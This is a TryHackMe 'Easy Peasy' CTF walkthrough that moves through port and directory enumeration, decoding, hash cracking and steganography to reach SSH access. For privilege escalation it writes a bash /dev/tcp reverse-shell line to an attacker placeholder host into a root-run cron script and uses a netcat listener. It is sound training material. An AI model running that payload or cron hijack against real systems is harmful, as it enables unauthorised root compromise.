TryHackMe - Easy Peasy CTF
Overview
Easy Peasy is a beginner Linux CTF focused on enumeration, hidden directories, decoding, hash cracking, steganography, SSH access, and privilege escalation through a writable cron script.

1. Enumeration
nmap -sC -sV <TARGET_IP>
Open ports found:

Port	Service	Version
80/tcp	HTTP	nginx 1.16.1
6498/tcp	SSH	OpenSSH 7.6p1 Ubuntu
65524/tcp	HTTP	Apache httpd 2.4.43
2. Web Enumeration
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://<TARGET_IP>:65524 -w /usr/share/wordlists/dirb/common.txt
Interesting paths found:

/hidden/
/hidden/whatever/
/robots.txt
Checking the page source of /hidden/ revealed a Base62 encoded string:

ObsJmP173N2X6dOrAgEAL0Vu
Decoding it with CyberChef using From Base62 gave a hidden path:

/n0th1ng3ls3m4tt3r
3. Hash and Steganography
Inside the hidden path, the page source contained an image and a SHA256 hash:

<img src="binarycodepixabay.jpg" width="140px" height="140px"/>
<p>940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81</p>
The hash was cracked using the provided wordlist. The result was used as the passphrase for steghide.

steghide extract -sf binarycodepixabay.jpg
cat secrettext.txt
The extracted file contained SSH credentials:

username: boring
password: [REDACTED - binary encoded]
The password was binary encoded and decoded to get the SSH password.

4. SSH Access
ssh boring@<TARGET_IP> -p 6498
After logging in, the user flag was found.

Flag: [REDACTED]
5. Privilege Escalation
While enumerating the system, a writable cron script was found in /var/www:

ls -la /var/www
cat /var/www/.mysecretcronjob.sh
The script contained a comment indicating it runs as root:

#!/bin/bash
# i will run as root
Since the script was writable, a reverse shell was added:

echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/9988 0>&1' > .mysecretcronjob.sh
Listener on the attacker machine:

nc -lvnp 9988
After the cron job executed, a root shell was received and the root flag was read.

Root Flag: [REDACTED]

Lessons Learned
Always check page source, not only visible page content.
Hidden directories can lead to encoded data and extra paths.
A hash length helps identify the hash type. SHA256 is 64 hex characters.
Steganography can hide credentials inside images.
Writable cron scripts running as root are a direct privilege escalation path.
